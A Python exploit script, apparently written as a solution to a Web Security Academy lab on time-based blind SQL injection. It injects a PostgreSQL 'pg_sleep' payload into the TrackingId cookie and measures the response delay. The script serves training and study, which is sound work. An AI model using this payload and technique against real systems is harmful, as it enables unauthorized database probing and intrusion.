# python sql_injection_solution_14.py -t https://0a49000303f0c42c81107ab7007b0022.web-security-academy.net/ --proxy http://127.0.0.1:8080

import re
import urllib.parse
import argparse
import time
# pip install httpx[http2]
import httpx   # Thay vì requests

class SQLInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        
        # Tạo httpx Client với HTTP/2
        self.session = httpx.Client(
            http2=True,           # Bật HTTP/2
            timeout=30,           # Timeout 30s
            verify=False,         # Tắt SSL verify
            proxy=proxy,          # Proxy (1 string)
            follow_redirects=True # Tự động follow redirect
        )
        
        self.original_tracking_id = ''
        self.original_session = ''
        self.domain = ''
        self.string_data = []

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def fetch_url(self, clear=False):
        if clear == True:
            self.session.cookies.clear()

        url = self.url + "/"
        res = self.session.get(url)

        # httpx: cookies là httpx.Cookies
        self.original_tracking_id = self.session.cookies.get('TrackingId')
        self.original_session = self.session.cookies.get('session')
        
        # httpx không có list_domains() → dùng domain từ URL
        self.domain = self.url.replace('https://', '').replace('http://', '').split('/')[0]
        
        print(f"[*] Original TrackingId: {self.original_tracking_id} and session: {self.original_session}")
        print(f"[!] DEBUG domain: {self.domain}")

        match = re.findall(r"Congratulations, you solved the lab!", res.text)
        if match:
            print(f"[!] DEBUG {match}")
            return match[0]
        return None

    def send_payload(self, query, delay=5):
        """
        Gửi payload time-based blind SQLi.
        Trả về True nếu server sleep (điều kiện đúng), False nếu server không sleep.
        """
        url = self.url + "/"

        payload = f"{self.original_tracking_id}{query}"
        print(f"[!] DEBUG: {payload}")
        
        # URL-encode urllib.parse.quote_plus(payload, safe='') có nghĩa là mã hóa toàn bộ payload thành URL encoding, không giữ nguyên bất kỳ ký tự đặc biệt nào
        payload_encode_url = urllib.parse.quote_plus(payload, safe='')
        
        # Set cookie trong httpx
        self.session.cookies.set('TrackingId', payload_encode_url, domain=self.domain)
        self.session.cookies.set('session', self.original_session, domain=self.domain)

        start = time.time()
        res = self.session.get(url)
        print(f"[!] DEBUG HTTP version: {res.http_version}")
        elapsed = time.time() - start

        print(f"[!] DEBUG elapsed: {elapsed:.2f}s")

        threshold = delay * 0.8
        return elapsed >= threshold


def main():
    parser = argparse.ArgumentParser(description="Lab: Blind SQL injection with time delays")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.proxy)
    exploit_bot.fetch_url()
    print(f"\n[*] Results exploit")
    results = exploit_bot.send_payload(query="'; SELECT pg_sleep(10) --", delay=10)
    if results == True:
        print(f"Server sleep 10s")
    check = exploit_bot.fetch_url(clear=True)
    print(f"[*] {check}")

if __name__ == "__main__":
    main()